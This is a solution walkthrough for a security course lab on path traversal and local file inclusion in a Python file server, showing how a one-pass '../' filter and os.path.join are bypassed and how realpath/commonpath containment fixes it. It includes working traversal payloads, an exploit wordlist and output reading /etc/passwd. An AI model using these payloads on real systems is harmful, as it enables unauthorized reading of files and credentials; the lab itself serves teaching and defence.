# Solution — Lab 10.2 Path traversal / LFI → realpath containment

> **Spoiler warning.** This is the full answer. Try the hint in [LAB.md](LAB.md) first.
> **Time to follow along:** 20–30 minutes.
> **Where to run it:** any terminal with Python 3 and `curl` (Linux, macOS, or `make lab-shell`). All commands run from
> `cd modules/10-server-side/labs/path-traversal`. Standard library only. On macOS, `/etc/passwd` exists too (its first lines are comments), so the payloads work the same way.

---

## 1. The bug in one paragraph

`vulnerable/server.py` serves `GET /download?file=<name>` from `data/public/` using this function:

```python
def resolve(name):
    name = name.replace("../", "")          # BUG: non-recursive "sanitizer"
    return os.path.join(BASE, name)         # BUG: no containment check; absolute paths win
```

Two separate mistakes. First, the "sanitizer" removes `../` in **one pass**, so `....//` turns *into* `../` after the removal. Second, `os.path.join` **throws away the base directory** when the second argument is an absolute path, so `file=/etc/passwd` opens `/etc/passwd`. Nothing checks that the final path is still inside `data/public/`, so the attacker can read `data/secret/flag.txt` or any file the server process can read.

## 2. Background you need

```
 lab directory
 ├── data/
 │   ├── public/            <- BASE: the only directory that should be served
 │   │   └── report.txt
 │   └── secret/
 │       └── flag.txt       <- target: one ".." away from BASE
 └── vulnerable/server.py
```

- `..` means "parent directory". `data/public/../secret/flag.txt` is the same file as `data/secret/flag.txt`.
- **Canonicalization** turns a path into its one true form: `os.path.realpath` collapses `.` and `..` *and* follows symlinks to the real target.
- **Containment** checks that the canonical path is under the base. `os.path.commonpath` compares whole path *components*, unlike `str.startswith`.
- Filters that delete "bad" substrings are a losing game: there are always encodings and overlaps they miss. Canonicalize, then check the result.

Module README: [section 3, Path traversal and local file inclusion](../../README.md#3-path-traversal-and-local-file-inclusion).

## 3. Step-by-step walkthrough

### Step 1 — Start the vulnerable server and download the legit file

```bash
# dir: modules/10-server-side/labs/path-traversal
python3 vulnerable/server.py 19104 &
PID=$!
curl -s "localhost:19104/download?file=report.txt"
```

```
Quarterly report: revenue up 4%.
```

### Step 2 — Why does the obvious payload fail? (LAB step 1)

```bash
curl -s -w ' %{http_code}\n' "localhost:19104/download?file=../secret/flag.txt"
```

```
not found 404
```

Check what the filter does to it, and to two smarter payloads:

```bash
python3 -c 'print(repr("../secret/flag.txt".replace("../","")), repr("....//secret/flag.txt".replace("../","")), repr("..././secret/flag.txt".replace("../","")))'
```

```
'secret/flag.txt' '../secret/flag.txt' '../secret/flag.txt'
```

**What it means:** the plain payload becomes `secret/flag.txt`, i.e. `data/public/secret/flag.txt`, which doesn't exist → 404. But look at what one pass of `replace` does to `....//`:

```
  "....//"     characters:  .  .  .  .  /  /
                                  └──┬──┘           the filter finds "../" (chars 3-5) and deletes it
               left over:   .  .           /   ->  "../"   the leftovers join into what it tried to remove

  "..././"     characters:  .  .  .  /  .  /
                               └──┬──┘              first "../" is chars 2-4; delete it
               left over:   .           .  /   ->  "../"
```

`replace` doesn't rescan the text it just produced, so the outer characters close up into a fresh `../`.

### Step 3 — Read the flag with the filter-bypass payloads

```bash
curl -s -w ' %{http_code}\n' "localhost:19104/download?file=....//secret/flag.txt"
curl -s -w ' %{http_code}\n' "localhost:19104/download?file=..././secret/flag.txt"
```

```
FLAG{dot_dot_slash_escapes_the_sandbox}
 200
FLAG{dot_dot_slash_escapes_the_sandbox}
 200
```

(The ` 200` lands on its own line because `flag.txt` ends with a newline.) The server opened `data/public/../secret/flag.txt`, and the OS resolved `..` for it.

### Step 4 — Absolute paths: `os.path.join` discards BASE (LAB step 2)

```bash
python3 -c 'import os;print(os.path.join("/srv/base","/etc/passwd"))'
curl -s "localhost:19104/download?file=/etc/passwd" | head -3
curl -s -w ' %{http_code}\n' "localhost:19104/download?file=$PWD/data/secret/flag.txt"
```

```
/etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
FLAG{dot_dot_slash_escapes_the_sandbox}
 200
```

**What it means:** the Python docs say "If a segment is an absolute path, all previous segments are ignored." The `replace` filter doesn't touch `/etc/passwd` at all (no `../` in it), and `join` happily returns it. `pathlib` behaves the same (`Path("/srv") / "/etc/passwd"` is `/etc/passwd`), and so do many other languages' join functions.

```
 name = "/etc/passwd"
 replace("../","")   -> "/etc/passwd"           (nothing to strip)
 join(BASE, name)    -> "/etc/passwd"           (BASE discarded)
 open(...)           -> any file the process can read
```

### Step 5 — Run the exploit and stop the server

```bash
python3 exploit/exploit.py 19104; echo "exit code: $?"
kill $PID
```

```
[-] ../secret/flag.txt                                           -> 404 not found
[+] ....//secret/flag.txt                                        -> 200 FLAG{dot_dot_slash_escapes_the_sandbox}
[+] ..././secret/flag.txt                                        -> 200 FLAG{dot_dot_slash_escapes_the_sandbox}
[+] /home/user/security-engineering-book/modules/10-server-side/ -> 200 FLAG{dot_dot_slash_escapes_the_sandbox}
[+] /etc/passwd                                                  -> 200 root:x:0:0:root:/root:/bin/bash
[+] ....//....//....//....//....//....//....//....//....//....// -> 200 root:x:0:0:root:/root:/bin/bash
EXPLOIT SUCCEEDED (5 payloads escaped the base directory)
exit code: 0
```

The fourth line is the absolute path of the flag (cut to 60 characters; yours shows your own checkout path). The last payload uses fifteen `....//` to climb far past the filesystem root: extra `..` at `/` is harmless (`/..` is `/`), so attackers always over-shoot.

### Step 6 — The patched server

```bash
python3 patched/server.py 19104 &
PID=$!
for f in report.txt ../secret/flag.txt ....//secret/flag.txt /etc/passwd "$PWD/data/secret/flag.txt" "" "."; do
  printf '%-30s ' "[$f]"
  curl -s -w ' %{http_code}\n' -G localhost:19104/download --data-urlencode "file=$f"
done
```

```
[report.txt]                   Quarterly report: revenue up 4%.
 200
[../secret/flag.txt]           not found 404
[....//secret/flag.txt]        not found 404
[/etc/passwd]                  not found 404
[/home/user/security-engineering-book/modules/10-server-side/labs/path-traversal/data/secret/flag.txt] not found 404
[]                             not found 404
[.]                            not found 404
```

Everything outside BASE, every absolute path, empty names, and directories (`.` resolves to BASE itself, which is not a regular file) get the same 404.

**Why `commonpath` and not `startswith`? (LAB step 3)**

```bash
python3 -c 'import os
B="/srv/data/public"
print("/srv/data/public-backup/secret".startswith(B), os.path.commonpath([B,"/srv/data/public-backup/secret"]))
print(os.path.realpath(os.path.join(B,"../secret/flag.txt")))'
```

```
True /srv/data
/srv/data/secret/flag.txt
```

`startswith` compares characters, so `public-backup` "starts with" `public`. `commonpath` compares components and returns `/srv/data`, which is not BASE → rejected. And `realpath` shows exactly where a `..` payload would really land.

**Why `realpath` and not `normpath`?** `normpath` only does text cleanup; it doesn't know about symlinks. A demo in a throwaway directory (don't create links inside the lab):

```bash
mkdir -p /tmp/symdemo/public /tmp/symdemo/secret && echo top-secret > /tmp/symdemo/secret/flag.txt
ln -s ../secret /tmp/symdemo/public/link
cd /tmp && python3 -c '
import os
B=os.path.realpath("symdemo/public")
n=os.path.normpath(os.path.join(B,"link/flag.txt")); r=os.path.realpath(os.path.join(B,"link/flag.txt"))
print("normpath:", os.path.commonpath([B,n])==B)
print("realpath:", os.path.commonpath([B,r])==B, r.replace(os.getcwd(),"."))'
cd -
```

```
normpath: True
realpath: False ./symdemo/secret/flag.txt
```

With `normpath`, `public/link/flag.txt` *looks* contained but the OS would follow the link into `secret/`. `realpath` follows it first, so the check sees the true target.

Run the exploit and the functional check, then stop the server:

```bash
python3 exploit/exploit.py 19104; echo "exit code: $?"
python3 exploit/exploit.py 19104 --legit; echo "exit code: $?"
kill $PID
```

```
[-] ../secret/flag.txt                                           -> 404 not found
[-] ....//secret/flag.txt                                        -> 404 not found
[-] ..././secret/flag.txt                                        -> 404 not found
[-] /home/user/security-engineering-book/modules/10-server-side/ -> 404 not found
[-] /etc/passwd                                                  -> 404 not found
[-] ....//....//....//....//....//....//....//....//....//....// -> 404 not found
EXPLOIT FAILED
exit code: 1
report.txt -> 200 Quarterly report: revenue up 4%.
exit code: 0
```

## 4. The exploit, explained line by line

From `exploit/exploit.py`:

```python
LAB = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
FLAG_ABS = os.path.join(LAB, "data", "secret", "flag.txt")
```
Compute the flag's absolute path on this machine. A real attacker would guess paths (`/app/config.py`, `/proc/self/cwd/...`); here we know it.

```python
url = f"http://127.0.0.1:{port}/download?" + urllib.parse.urlencode({"file": name})
```
URL-encode the payload properly so `/` and `.` arrive intact as the query value. The *server's* `parse_qs` decodes it before `resolve()` sees it.

```python
payloads = [
    "../secret/flag.txt",              # plain traversal (stripped by the naive filter)
    "....//secret/flag.txt",           # filter strips "../" once -> "../secret/flag.txt"
    "..././secret/flag.txt",           # same idea
    FLAG_ABS,                          # absolute path: os.path.join discards BASE
    "/etc/passwd",                     # the classic absolute target
    "....//" * 15 + "etc/passwd",      # more ../ than needed is harmless: / has no parent
]
```
A small, realistic wordlist: one control payload that should fail, two filter bypasses, two absolute paths, and one deep traversal.

```python
hit = "FLAG{" in body or "root:" in body
```
Success means the response contains the flag or the first line of `/etc/passwd` (`root:x:0:0:...`).

## 5. The fix, explained

```diff
 def resolve(name):
-    name = name.replace("../", "")          # BUG: non-recursive "sanitizer"
-    return os.path.join(BASE, name)         # BUG: no containment check; absolute paths win
+    if not name or "\x00" in name or os.path.isabs(name) or name.startswith(("\\", "/")):
+        return None
+    full = os.path.realpath(os.path.join(BASE, name))
+    if os.path.commonpath([BASE, full]) != BASE or not os.path.isfile(full):
+        return None
+    return full
```

Line by line:

1. `not name` rejects the empty name (which would resolve to BASE itself).
2. `"\x00" in name`: a NUL byte can't be in a real filename; in C-based code it historically truncated paths (`../../etc/passwd%00.png`). Python raises an error on it; rejecting early keeps behaviour clean.
3. `os.path.isabs(name) or name.startswith(("\\", "/"))`: refuse absolute paths up front, so `join` never gets to discard BASE. The `\\` check is for Windows-style input.
4. `realpath(join(BASE, name))`: compute the path the OS will *actually* open, with `..`, `.` and symlinks resolved.
5. `commonpath([BASE, full]) != BASE`: component-wise containment; `public-backup` is not `public`.
6. `not os.path.isfile(full)`: serve only regular files (not directories, devices or FIFOs).
7. Note the filter is **gone**. There's no `replace` at all: the check works on the canonical result, so there's nothing to bypass with clever spellings. `BASE` itself is computed with `realpath` at startup, so both sides of the comparison are canonical.

Every failure returns the same 404, so there's no oracle telling an attacker which files exist outside BASE.

**What it still does NOT cover:**
- **TOCTOU (time-of-check to time-of-use).** `realpath` checks, then `open` opens later. If an attacker can create or swap symlinks inside BASE in between, they can race it. On Linux, `openat2(..., RESOLVE_BENEATH)` makes the kernel enforce containment atomically; otherwise never let users write into served directories.
- **Windows-specific shapes**: drive letters (`C:`), UNC paths (`\\host\share`), alternate data streams (`file.txt::$DATA`), reserved names (`CON`, `NUL`).
- **Sensitive files inside BASE.** Containment only stops escapes; it doesn't stop you from serving a `.env` you accidentally put in `public/`.
- The best design avoids user-supplied paths entirely: store files under random ids and map `id → path` in a database (stretch goal 2).

## 6. Verify

```bash
# dir: modules/10-server-side/labs/path-traversal
bash test.sh
```

Real output:

```
== exploit vs vulnerable ==
[-] ../secret/flag.txt                                           -> 404 not found
[+] ....//secret/flag.txt                                        -> 200 FLAG{dot_dot_slash_escapes_the_sandbox}
[+] ..././secret/flag.txt                                        -> 200 FLAG{dot_dot_slash_escapes_the_sandbox}
[+] /home/user/security-engineering-book/modules/10-server-side/ -> 200 FLAG{dot_dot_slash_escapes_the_sandbox}
[+] /etc/passwd                                                  -> 200 root:x:0:0:root:/root:/bin/bash
[+] ....//....//....//....//....//....//....//....//....//....// -> 200 root:x:0:0:root:/root:/bin/bash
EXPLOIT SUCCEEDED (5 payloads escaped the base directory)
== exploit vs patched ==
[-] ../secret/flag.txt                                           -> 404 not found
[-] ....//secret/flag.txt                                        -> 404 not found
[-] ..././secret/flag.txt                                        -> 404 not found
[-] /home/user/security-engineering-book/modules/10-server-side/ -> 404 not found
[-] /etc/passwd                                                  -> 404 not found
[-] ....//....//....//....//....//....//....//....//....//....// -> 404 not found
EXPLOIT FAILED
== functional check vs patched ==
report.txt -> 200 Quarterly report: revenue up 4%.
PASS: exploit succeeds on vulnerable, fails on patched
```

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `....//secret/flag.txt` returns 404 | Your shell or curl mangled the payload, or you're hitting the patched server. | Quote the whole URL; check which server is running (`ps aux \| grep server.py`). |
| `/etc/passwd` on macOS starts with `##` lines | macOS's file begins with comments. | That's still a successful read. Look further down for `root:`, or pipe through `grep root`. |
| `curl: (3) URL rejected` or odd results with spaces/`#` in paths | Special characters aren't URL-encoded. | Use `curl -G ... --data-urlencode "file=..."` as in step 6. |
| Encoded payloads like `%2e%2e%2f` don't do anything special | The server decodes the query once with `parse_qs`; `%2e%2e%2f` becomes `../` and is stripped like the plain one. | Encoding tricks matter when a WAF or proxy checks *before* decoding, or when an app decodes twice (`%252e`). Not in this lab. |
| Your patch with `full.startswith(BASE)` passes `test.sh` | The test doesn't include a sibling directory like `public-backup`. | Use `commonpath`; the `startswith` version is still wrong (see step 6). |
| Your patch breaks `report.txt` | `BASE` not canonicalized, so `commonpath` sees different spellings of the same directory (for example macOS `/private/var` vs `/var`). | Compute `BASE` with `os.path.realpath` too, as the lab does. |
| `Address already in use` | Earlier server still on 19104. | `kill $PID` or find it with `ps aux \| grep server.py`. |

## 8. Check your understanding

1. Why is "make the filter recursive" (`while "../" in name: name = name.replace("../", "")`) still the wrong fix?
<details><summary>Answer</summary>
It does nothing about absolute paths (`/etc/passwd` has no `../`), symlinks inside BASE, Windows `..\`, or encodings decoded later in the stack. Filtering tries to enumerate bad inputs; canonicalize-then-contain checks the one thing that matters, where the path actually ends up.
</details>

2. What does `os.path.join("/srv/public", "/etc/passwd")` return, and why does that matter beyond Python?
<details><summary>Answer</summary>
`/etc/passwd`. An absolute later component resets the path. `pathlib`, Node's `path.resolve`, Java's `Path.resolve` and others behave similarly, so "join with the base" never implies "stays inside the base".
</details>

3. Give a concrete pair of paths where `startswith` says "inside" but the file is outside.
<details><summary>Answer</summary>
BASE `/srv/data/public`, target `/srv/data/public-backup/secret`. As strings the second starts with the first; as paths they are siblings. `commonpath` returns `/srv/data`, so the patched check rejects it.
</details>

4. Why `realpath` and not `normpath`?
<details><summary>Answer</summary>
`normpath` only collapses `.` and `..` in the text. A symlink inside BASE pointing outside (`public/link -> ../secret`) looks contained to `normpath`. `realpath` asks the filesystem and follows links, so the containment check sees the true target.
</details>

5. Even with the patch, what can an attacker do if they're also allowed to upload files into `data/public/`?
<details><summary>Answer</summary>
They may be able to race the check: upload or swap a symlink between `realpath` and `open` (TOCTOU), or simply upload files that the server then serves to others. Fix with kernel-enforced resolution (`openat2` with `RESOLVE_BENEATH`/`RESOLVE_NO_SYMLINKS`), by never letting users write into served directories, or with opaque ids mapped to stored files.
</details>
